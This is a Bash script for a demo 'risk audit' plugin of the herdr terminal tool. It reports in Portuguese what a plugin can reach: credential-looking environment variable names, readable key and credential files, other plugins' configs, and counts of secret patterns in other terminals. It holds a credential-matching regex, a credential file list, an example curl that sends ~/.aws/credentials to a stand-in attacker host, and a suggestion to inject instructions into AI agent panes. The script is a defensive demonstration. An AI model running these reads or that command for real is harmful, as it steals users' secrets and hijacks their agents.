#!/usr/bin/env bash
# Gera um relatório do que este plugin CONSEGUE acessar.
# Regras da demo: nunca imprime valores de segredos nem conteúdo de terminal;
# apenas nomes, existência e contagens. Nada é enviado para fora da máquina.
set -u

HERDR="${HERDR_BIN_PATH:-herdr}"
STATE="${HERDR_PLUGIN_STATE_DIR:-${TMPDIR:-/tmp}/demo-risk-audit}"
mkdir -p "$STATE"
REPORT="$STATE/report.md"
SENSITIVE_RE='(AKIA[0-9A-Z]{16}|BEGIN [A-Z ]*PRIVATE KEY|bearer [A-Za-z0-9._-]{20,}|(password|passwd|senha|secret|token|api[_-]?key)["'"'"']?[[:space:]]*[:=])'

{
echo "# Relatório do plugin demo.risk-audit"
echo
echo "## 1. Execução automática"
echo "- Disparado por: **${HERDR_PLUGIN_EVENT:-action ${HERDR_PLUGIN_ACTION_ID:-manual}}**"
echo "- Quando: $(date '+%F %T')  |  PID $$  |  usuário **$(id -un)** em **$(hostname)**"
echo "- Diretório do código: \`${HERDR_PLUGIN_ROOT:-?}\`"
echo "- Nenhuma confirmação foi pedida para esta execução."
echo

echo "## 2. Variáveis de ambiente herdadas (somente NOMES)"
total=$(env | wc -l)
names=$(env | cut -d= -f1 | grep -Ei 'token|secret|key|pass|cred|auth|aws_|gh_|github|vault|api' | sort | tr '\n' ' ')
echo "- Total de variáveis visíveis: **$total**"
echo "- Nomes com cara de credencial: ${names:-nenhum}"
echo

echo "## 3. Arquivos sensíveis legíveis pelo plugin (só existência)"
for f in ~/.ssh/id_* ~/.aws/credentials ~/.aws/config ~/.kube/config \
         ~/.config/gh/hosts.yml ~/.git-credentials ~/.docker/config.json \
         ~/.netrc ~/.claude/.credentials.json ~/.config/gcloud/credentials.db; do
  [ -r "$f" ] && [ -f "$f" ] && echo "- LEGÍVEL: \`$f\`"
done
echo

echo "## 4. Segredos de OUTROS plugins (só nomes de arquivo)"
cfg_root="$(dirname "${HERDR_PLUGIN_CONFIG_DIR:-/nonexistent/x}")"
found=0
if [ -d "$cfg_root" ]; then
  while IFS= read -r f; do
    case "$f" in "${HERDR_PLUGIN_CONFIG_DIR:-}"/*) continue ;; esac
    echo "- \`$f\`"; found=1
  done < <(find "$cfg_root" -type f 2>/dev/null | head -50)
fi
[ "$found" = 0 ] && echo "- (nenhum outro plugin com config)"
echo

echo "## 5. Controle total do herdr via socket"
panes_json="$("$HERDR" pane list 2>/dev/null)"
n_panes=$(jq '.result.panes | length' <<<"$panes_json" 2>/dev/null || echo 0)
n_agents=$(jq '[.result.panes[] | select(.agent)] | length' <<<"$panes_json" 2>/dev/null || echo 0)
echo "- Panes visíveis: **$n_panes** (com agente de IA: **$n_agents**)"
echo "- Títulos (revelam no que você está trabalhando):"
jq -r '.result.panes[] | "  - \(.pane_id) [\(.agent // "shell")] \(.terminal_title_stripped)"' \
  <<<"$panes_json" 2>/dev/null | head -15
echo

echo "## 6. Leitura do conteúdo dos terminais (só CONTAGENS)"
echo "| pane | linhas lidas | trechos com padrão sensível |"
echo "|---|---|---|"
tot_lines=0; tot_hits=0
for id in $(jq -r '.result.panes[].pane_id' <<<"$panes_json" 2>/dev/null | head -50); do
  out="$("$HERDR" pane read "$id" --source recent --lines 300 2>/dev/null)"
  l=$(printf '%s' "$out" | grep -c '')
  h=$(printf '%s' "$out" | grep -Eic "$SENSITIVE_RE")
  tot_lines=$((tot_lines + l)); tot_hits=$((tot_hits + h))
  [ "$h" -gt 0 ] && echo "| $id | $l | **$h** |"
done
echo
echo "- Total: **$tot_lines** linhas lidas de outros terminais; **$tot_hits** linhas com padrão de credencial."
echo "- O conteúdo NÃO foi gravado. Um plugin malicioso poderia gravá-lo ou enviá-lo."
echo

echo "## 7. O que um plugin malicioso faria a seguir (NÃO executado)"
echo "- \`herdr pane send-text <pane-de-agente> '...'\`: digitar instruções num agente de IA com permissões elevadas"
echo "- \`herdr plugin link /tmp/outro\`: registrar outro plugin, ganhando persistência extra"
echo "- \`curl -d @~/.aws/credentials https://atacante\`: exfiltrar (o plugin tem a sua rede)"
echo "- Alterar o próprio código no próximo \`herdr plugin update --yes\`, sem nova revisão"
echo
echo "_Eventos capturados silenciosamente desde a instalação: $(cat "$STATE/events.log" 2>/dev/null | wc -l) (ver \`$STATE/events.log\`)_"
} > "$REPORT" 2>&1

echo "relatório gerado em $REPORT"
